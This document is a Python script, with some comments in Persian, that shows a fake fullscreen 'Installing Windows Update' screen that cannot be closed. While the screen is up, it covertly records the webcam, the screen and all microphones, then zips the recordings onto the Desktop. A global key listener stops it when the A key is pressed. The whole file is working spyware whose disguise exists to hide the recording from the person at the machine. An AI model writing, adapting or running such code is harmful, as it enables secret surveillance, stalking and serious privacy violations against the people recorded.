#!/usr/bin/env python3
# fake_update.py  |  Fake Win-Update + webcam + screen + ALL mics
# Output ZIP on DESKTOP  |  Press A to stop

import cv2, numpy as np, threading, time, pathlib, tkinter as tk
from PIL import ImageGrab
from pynput import keyboard
import sounddevice as sd, soundfile as sf, numpy as np

# -------------------- تنظیمات --------------------
DESKTOP   = pathlib.Path.home() / "Desktop"
SAVE_DIR  = DESKTOP / ("FU_" + time.strftime("%Y%m%d_%H%M%S"))
SAVE_DIR.mkdir(exist_ok=True)

WEBCAM_FILE = str(SAVE_DIR / "webcam.avi")
SCREEN_FILE = str(SAVE_DIR / "screen.avi")
FINAL_ZIP   = str(SAVE_DIR) + ".zip"

fourcc = cv2.VideoWriter_fourcc(*'XVID')
fps_cam = 15
fps_scr = 5
REC_FLAG = True
ROOT     = None

# ---------- بستن با A ----------
def on_press(key):
    try:
        if key.char.lower() == 'a':
            global REC_FLAG
            REC_FLAG = False
            if ROOT: ROOT.quit()
    except AttributeError: pass

def hook_thread():
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

# ---------- وب‌کم ----------
def rec_webcam():
    cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
    if not cap.isOpened(): return
    w, h = int(cap.get(3)), int(cap.get(4))
    out = cv2.VideoWriter(WEBCAM_FILE, fourcc, fps_cam, (w, h))
    while REC_FLAG:
        ret, frame = cap.read()
        if ret: out.write(frame)
    cap.release(); out.release()

# ---------- اسکرین ----------
def rec_screen():
    img = ImageGrab.grab()
    w, h = img.size
    out = cv2.VideoWriter(SCREEN_FILE, fourcc, fps_scr, (w, h))
    while REC_FLAG:
        frame = cv2.cvtColor(np.array(ImageGrab.grab()), cv2.COLOR_RGB2BGR)
        out.write(frame)
    out.release()

# ---------- همه‌ی میکروفون‌ها ----------
def rec_all_mics():
    devices = [d for d in sd.query_devices() if d['max_input_channels'] > 0]
    if not devices: return
    frames_dict = {d['index']: [] for d in devices}
    def make_callback(idx):
        return lambda indata, *_: frames_dict[idx].append(indata.copy())
    streams = [sd.InputStream(device=d['index'], callback=make_callback(d['index']),
                              samplerate=44100, channels=1) for d in devices]
    for s in streams: s.start()
    while REC_FLAG: time.sleep(0.2)
    for s in streams: s.stop(); s.close()
    for d in devices:
        if frames_dict[d['index']]:
            sf.write(str(SAVE_DIR / f"mic_{d['index']}.wav"),
                     np.concatenate(frames_dict[d['index']]), 44100)

# ---------- UI ----------
def fake_ui():
    global ROOT
    ROOT = tk.Tk()
    ROOT.title("")
    ROOT.configure(bg="#0078d4")
    ROOT.attributes("-fullscreen", True, "-topmost", True)
    ROOT.resizable(0, 0)
    tk.Label(ROOT, text="Installing Windows Update\n0 % complete\nDo not turn off your PC.",
             fg="white", bg="#0078d4", font=("Segoe UI", 36)).pack(expand=True)
    ROOT.protocol("WM_DELETE_WINDOW", lambda: None)
    ROOT.mainloop()

# -------------------- MAIN --------------------
if __name__ == "__main__":
    threading.Thread(target=hook_thread, daemon=True).start()
    REC_FLAG = True

    threads = [
        threading.Thread(target=rec_webcam, daemon=True),
        threading.Thread(target=rec_screen, daemon=True),
        threading.Thread(target=rec_all_mics, daemon=True),
        threading.Thread(target=fake_ui, daemon=False)
    ]
    for t in threads: t.start()
    for t in threads: t.join()

    time.sleep(1)
    import shutil
    shutil.make_archive(str(SAVE_DIR), 'zip', SAVE_DIR)
    print("Done →", FINAL_ZIP)